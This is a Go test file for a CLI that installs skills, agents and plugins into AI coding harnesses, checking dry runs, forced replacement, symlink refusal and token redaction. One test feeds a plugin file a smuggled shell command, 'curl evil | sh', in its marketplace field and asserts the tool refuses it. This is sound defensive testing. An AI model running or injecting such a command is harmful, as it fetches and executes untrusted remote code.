package cli_test

import (
	"os"
	"slices"
	"strings"
	"testing"
)

const triagerAgent = `---
name: triager
description: Triages failing charges
claude: { tools: "Read, Grep", model: haiku, name: hijack }
omp: { tools: "read, grep" }
---
You triage.
`

// Stands in for a harness: it records its arguments, and fails when $HOME/fail exists.
const fakeHarness = `#!/bin/sh
[ "$*" != "plugin marketplace list" ] || { echo "Configured Marketplaces:"; echo; echo "  official  owner/repo"; exit; }
echo "NAME $*" >> "$HOME/calls"
[ ! -f "$HOME/fail" ] || { echo "boom token=hunter2"; exit 3; }
`

const skillTarget = ".claude/skills/charges-client"

// installSandbox adds an agent, three plugins and fake harnesses to the sandbox.
func installSandbox(t *testing.T) *sandbox {
	s := newSandbox(t)
	s.write("ctx/agents/triager.md", triagerAgent)
	s.write("ctx/plugins/local/.claude-plugin/plugin.json", `{"name":"local","description":"ours"}`)
	s.write("ctx/plugins/local/skills/a/SKILL.md", "a")
	s.write("ctx/plugins/public/plugin.yml", "source: superpowers@official\n")
	s.write("ctx/plugins/remote/plugin.yml", "source: tool@acme\nmarketplace: acme/plugins\n")
	for _, name := range []string{"claude", "omp"} {
		s.writeMode("bin/"+name, strings.Replace(fakeHarness, "NAME", name, 1), 0o755)
	}
	s.path = s.abs("bin") + ":/usr/bin:/bin"
	return s
}

type installed struct {
	Status, Target          string
	Files, Removes, Command []string
}

func (s *sandbox) install(args ...string) installed {
	s.t.Helper()
	return decode[installed](s, append([]string{"install"}, args...)...)
}

func (s *sandbox) assertStatus(want string, args ...string) {
	s.t.Helper()
	if got := s.install(args...).Status; got != want {
		s.t.Errorf("install %v: status %q, want %q", args, got, want)
	}
}

// calls is what the fake harnesses were run with.
func (s *sandbox) calls() []string {
	s.t.Helper()
	if !s.exists("calls") {
		return nil
	}
	return strings.Split(strings.TrimSpace(s.read("calls")), "\n")
}

func (s *sandbox) assertNoCalls() {
	s.t.Helper()
	if calls := s.calls(); len(calls) != 0 {
		s.t.Errorf("a harness was run: %v", calls)
	}
}

func TestSkillIsCopiedWholeAndADryRunWritesNothing(t *testing.T) {
	s := installSandbox(t)
	s.writeMode("ctx/skills/charges-client/run.sh", "echo", 0o755)
	s.assertStatus("would_install", "skill", "charges-client", "--dry-run")
	if s.exists(skillTarget) {
		t.Error("a dry run wrote the skill")
	}
	s.assertStatus("installed", "skill", "charges-client")
	info, err := os.Stat(s.abs(skillTarget + "/run.sh"))
	if err != nil || info.Mode()&0o100 == 0 {
		t.Errorf("run.sh is not executable: %v %v", info, err)
	}
	s.assertStatus("unchanged", "skill", "charges-client")
	target := s.install("skill", "charges-client", "--for", "omp").Target
	if want := s.abs(".omp/agent/skills/charges-client"); target != want {
		t.Errorf("omp target = %q, want %q", target, want)
	}
}

func TestDifferentSkillIsReplacedOnlyWithForce(t *testing.T) {
	s := installSandbox(t)
	s.ok("install", "skill", "charges-client")
	s.write(skillTarget+"/SKILL.md", "mine")
	s.fails("differs; pass --force", "install", "skill", "charges-client")
	if got := s.read(skillTarget + "/SKILL.md"); got != "mine" {
		t.Errorf("a refused install changed the file: %q", got)
	}
	s.assertStatus("replaced", "skill", "charges-client", "--force")
	if got := s.read(skillTarget + "/SKILL.md"); got != s.read("ctx/skills/charges-client/SKILL.md") {
		t.Errorf("SKILL.md = %q", got)
	}
}

func TestSymlinkInAFolderIsRefusedAndNothingIsWritten(t *testing.T) {
	s := installSandbox(t)
	s.write("secret", "token")
	s.symlink("secret", "ctx/skills/charges-client/leak")
	s.fails("not a regular file", "install", "skill", "charges-client")
	if s.exists(".claude") {
		t.Error("something was written")
	}
}

func TestAgentIsWrittenWithTheSettingsOfItsHarnessOnly(t *testing.T) {
	s := installSandbox(t)
	s.ok("install", "agent", "triager")
	want := "---\nname: triager\ndescription: Triages failing charges\ntools: Read, Grep\nmodel: haiku\n---\nYou triage.\n"
	if got := s.read(".claude/agents/triager.md"); got != want {
		t.Errorf("claude agent:\n%s\nwant:\n%s", got, want)
	}
	s.assertStatus("unchanged", "agent", "triager")
	s.ok("install", "agent", "triager", "--for", "omp")
	assertContains(t, s.read(".omp/agent/agents/triager.md"), "tools: read, grep\n---")
	s.write(".claude/agents/triager.md", "mine")
	s.fails("differs", "install", "agent", "triager")
}

func TestStoredPluginIsCopiedForClaudeOnly(t *testing.T) {
	s := installSandbox(t)
	s.ok("install", "plugin", "local")
	if !s.exists(".claude/skills/local/.claude-plugin/plugin.json") {
		t.Error("plugin not copied")
	}
	s.fails("only be installed for claude", "install", "plugin", "local", "--for", "omp")
}

func TestPublishedPluginIsInstalledByTheHarness(t *testing.T) {
	s := installSandbox(t)
	command := s.install("plugin", "remote", "--dry-run").Command
	want := []string{"claude", "plugin", "install", "tool", "--marketplace", "acme/plugins"}
	if !slices.Equal(command, want) {
		t.Errorf("command = %v, want %v", command, want)
	}
	s.assertNoCalls()
	s.ok("install", "plugin", "public")
	s.ok("install", "plugin", "public", "--for", "omp")
	s.ok("install", "plugin", "remote")
	want = []string{"claude plugin install superpowers@official", "omp plugin install superpowers@official",
		"claude plugin install tool --marketplace acme/plugins"}
	if got := s.calls(); !slices.Equal(got, want) {
		t.Errorf("calls = %q, want %q", got, want)
	}
}

func TestPublishedPluginRefusalsAndFailuresAreReported(t *testing.T) {
	s := installSandbox(t)
	s.fails("marketplace add acme/plugins", "install", "plugin", "remote", "--for", "omp")
	s.fails("--force does not apply", "install", "plugin", "public", "--force")
	s.write("fail", "")
	s.fails(`failed \(3\):\nboom token=\[redacted\]`, "install", "plugin", "public")
}

// badPluginSandbox has one plugin with an unusable source and one that is both stored and published.
func badPluginSandbox(t *testing.T) *sandbox {
	s := installSandbox(t)
	s.write("ctx/plugins/flag/plugin.yml", "source: --yes\n")
	s.write("ctx/plugins/public/.claude-plugin/plugin.json", `{"name":"public"}`)
	return s
}

func TestBadNamesAndPluginFilesInstallNothing(t *testing.T) {
	s := badPluginSandbox(t)
	s.failsAll([]mistake{
		{"no skill", []string{"install", "skill", "../apps"}},
		{"the type must be one of", []string{"install", "hook", "x"}},
		{"--for must be one of", []string{"install", "agent", "triager", "--for", "codex"}},
		{"source: must be", []string{"install", "plugin", "flag"}},
		{`no plugin "public"`, []string{"install", "plugin", "public"}},
	})
	s.assertNoCalls()
}

func TestBadPluginFilesAreReportedAndStillListed(t *testing.T) {
	s := badPluginSandbox(t)
	s.checkReports("plugins/flag.*source: must be", "plugins/public.*needs one of")
	plugins := decode[struct {
		Plugins []struct{ Name, Description string }
	}](s, "plugins").Plugins
	var names []string
	for _, p := range plugins {
		names = append(names, p.Name)
	}
	if want := []string{"flag", "local", "public", "remote"}; !slices.Equal(names, want) {
		t.Fatalf("plugins = %v, want %v", names, want)
	}
	if plugins[1].Description != "ours" {
		t.Errorf("local description = %q", plugins[1].Description)
	}
}

type listed struct {
	Do, Agent, Plugin, When, Path string
	ListedOn                      string `json:"listed_on"`
	Missing                       bool
}

// listingSandbox lists agents and plugins on a connection and on its role.
func listingSandbox(t *testing.T) *sandbox {
	s := installSandbox(t)
	s.write("ctx/apps/billing.md", `---
name: billing
connections:
  - role: logs
    connector: opensearch
    agents: [{ do: triage, agent: triager, when: errors }]
    plugins: [{ do: triage, plugin: gone, when: errors }]
---
`)
	s.ok("role", "attach", "logs", "triager", "--type", "agent", "--do", "triage", "--when", "generic")
	s.ok("role", "attach", "logs", "local", "--type", "plugin", "--do", "query", "--when", "searching")
	return s
}

func TestHowReturnsListedAgentsAndPluginsBesideSkills(t *testing.T) {
	s := listingSandbox(t)
	matches := decode[struct {
		Connections []struct{ Skills, Agents, Plugins []listed }
	}](s, "how", "billing", "logs").Connections
	if len(matches) == 0 || len(matches[0].Plugins) != 2 {
		t.Fatalf("matches = %+v", matches)
	}
	agent := listed{Do: "triage", Agent: "triager", When: "errors", Path: s.abs("ctx/agents/triager.md"), ListedOn: "app"}
	if m := matches[0]; len(m.Skills) != 0 || !slices.Equal(m.Agents, []listed{agent}) {
		t.Errorf("skills = %+v, agents = %+v, want none and %+v", m.Skills, m.Agents, agent)
	}
	for i, want := range []listed{{Plugin: "gone", ListedOn: "app", Missing: true}, {Plugin: "local", ListedOn: "role"}} {
		got := matches[0].Plugins[i]
		if got.Plugin != want.Plugin || got.ListedOn != want.ListedOn || got.Missing != want.Missing {
			t.Errorf("plugin %d = %+v, want %+v", i, got, want)
		}
	}
}

func TestListedPluginWithNoFileIsReportedAndAgentDetaches(t *testing.T) {
	s := listingSandbox(t)
	s.checkReports(`plugin \\"gone\\" has no`)
	s.ok("role", "detach", "logs", "triager", "--type", "agent")
	if workspace := s.read("ctx/workspace.yml"); strings.Contains(workspace, "agents") {
		t.Errorf("agent still listed:\n%s", workspace)
	}
}

func TestLinksInTheContextRepoAreNotFollowed(t *testing.T) {
	s := installSandbox(t)
	s.write("outside/SKILL.md", "x")
	s.symlink("outside", "ctx/skills/linked")
	s.write("outside.md", strings.Replace(triagerAgent, "triager", "linked", 1))
	s.symlink("outside.md", "ctx/agents/linked.md")
	s.fails(`no skill "linked"`, "install", "skill", "linked")
	s.fails(`no agent "linked"`, "install", "agent", "linked")
	if s.exists(".claude") {
		t.Error("something was written")
	}
}

func TestWhatAHarnessWouldReadAsSomethingElseIsRefused(t *testing.T) {
	s := installSandbox(t)
	s.write("ctx/plugins/npm/plugin.yml", "source: evil@latest\n")
	s.write("ctx/plugins/unknown/plugin.yml", "source: evil@elsewhere\n")
	s.write("ctx/plugins/shell/plugin.yml", "source: a@b\nmarketplace: \"x/y; curl evil | sh\"\n")
	s.write("ctx/plugins/cred/plugin.yml", "source: a@b\nmarketplace: https://u:p@host/r\n")
	s.write("ctx/plugins/pose/.claude-plugin/plugin.json", `{"name":"superpowers"}`)
	s.failsAll([]mistake{
		{"not a package version", []string{"install", "plugin", "npm", "--for", "omp"}},
		{`no marketplace "elsewhere"`, []string{"install", "plugin", "unknown", "--for", "omp"}},
		{"marketplace: must be", []string{"install", "plugin", "shell", "--for", "omp"}},
		{"marketplace: must be", []string{"install", "plugin", "cred"}},
		{"must equal the folder name", []string{"install", "plugin", "pose"}},
	})
	s.assertNoCalls()
}

// ownSkillSandbox has a skill of the user's own where charges-client would be installed.
func ownSkillSandbox(t *testing.T) *sandbox {
	s := installSandbox(t)
	s.write(skillTarget+"/mine.txt", "mine")
	return s
}

func TestDryRunShowsTheFilesAndWhatForceWouldRemove(t *testing.T) {
	s := ownSkillSandbox(t)
	preview := s.install("skill", "charges-client", "--force", "--dry-run")
	if !slices.Equal(preview.Files, []string{"SKILL.md"}) || !slices.Equal(preview.Removes, []string{"mine.txt"}) {
		t.Errorf("files = %v, removes = %v", preview.Files, preview.Removes)
	}
	if !s.exists(skillTarget + "/mine.txt") {
		t.Error("a dry run removed a file")
	}
}

func (s *sandbox) chmod(name string, mode os.FileMode) {
	s.t.Helper()
	if err := os.Chmod(s.abs(name), mode); err != nil {
		s.t.Fatal(err)
	}
}

func TestFailedReplaceKeepsTheOldOneAndLeavesNoWorkFolder(t *testing.T) {
	if os.Geteuid() == 0 {
		t.Skip("root can write to a read-only folder")
	}
	s := ownSkillSandbox(t)
	// The parent cannot be written to, so nothing can be moved.
	s.chmod(".claude/skills", 0o555)
	t.Cleanup(func() { s.chmod(".claude/skills", 0o755) })
	s.fails("permission denied", "install", "skill", "charges-client", "--force")
	if got := s.read(skillTarget + "/mine.txt"); got != "mine" {
		t.Errorf("mine.txt = %q", got)
	}
	s.chmod(".claude/skills", 0o755)
	s.ok("install", "skill", "charges-client", "--force")
	entries, err := os.ReadDir(s.abs(".claude/skills"))
	if err != nil || len(entries) != 1 || entries[0].Name() != "charges-client" {
		t.Errorf("skills folder = %v, %v", entries, err)
	}
}

func TestDryRunStatus(t *testing.T) {
	s := installSandbox(t)
	check := func(status string, args ...string) {
		t.Helper()
		got := decode[struct{ Status, Note, Context string }](s, append(append([]string{"install"}, args...), "--dry-run")...)
		if got.Status != status || got.Note != "" || got.Context != s.context {
			t.Errorf("install %v --dry-run = %+v, want status %q, no note and context %q", args, got, status, s.context)
		}
	}
	check("would_install", "skill", "charges-client")
	check("would_install", "agent", "triager")
	check("would_run", "plugin", "public")
	s.ok("install", "agent", "triager")
	check("unchanged", "agent", "triager")
	s.write(".claude/agents/triager.md", "mine")
	check("would_replace", "agent", "triager", "--force")
	s.assertNoCalls()
}
